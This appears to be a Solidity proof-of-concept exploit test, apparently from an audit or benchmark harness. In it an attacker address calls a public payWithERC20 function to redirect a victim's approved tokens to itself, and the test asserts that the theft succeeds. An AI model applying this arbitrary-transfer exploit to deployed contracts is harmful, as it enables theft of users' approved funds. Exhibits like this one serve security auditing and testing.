// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim approves the protocol for normal fee payment (normal setup)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Closest realistic variant: re-init is blocked by reinitializer(5),
        // but the public payWithERC20 lets any caller redirect approved funds.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal funds");
    }
}
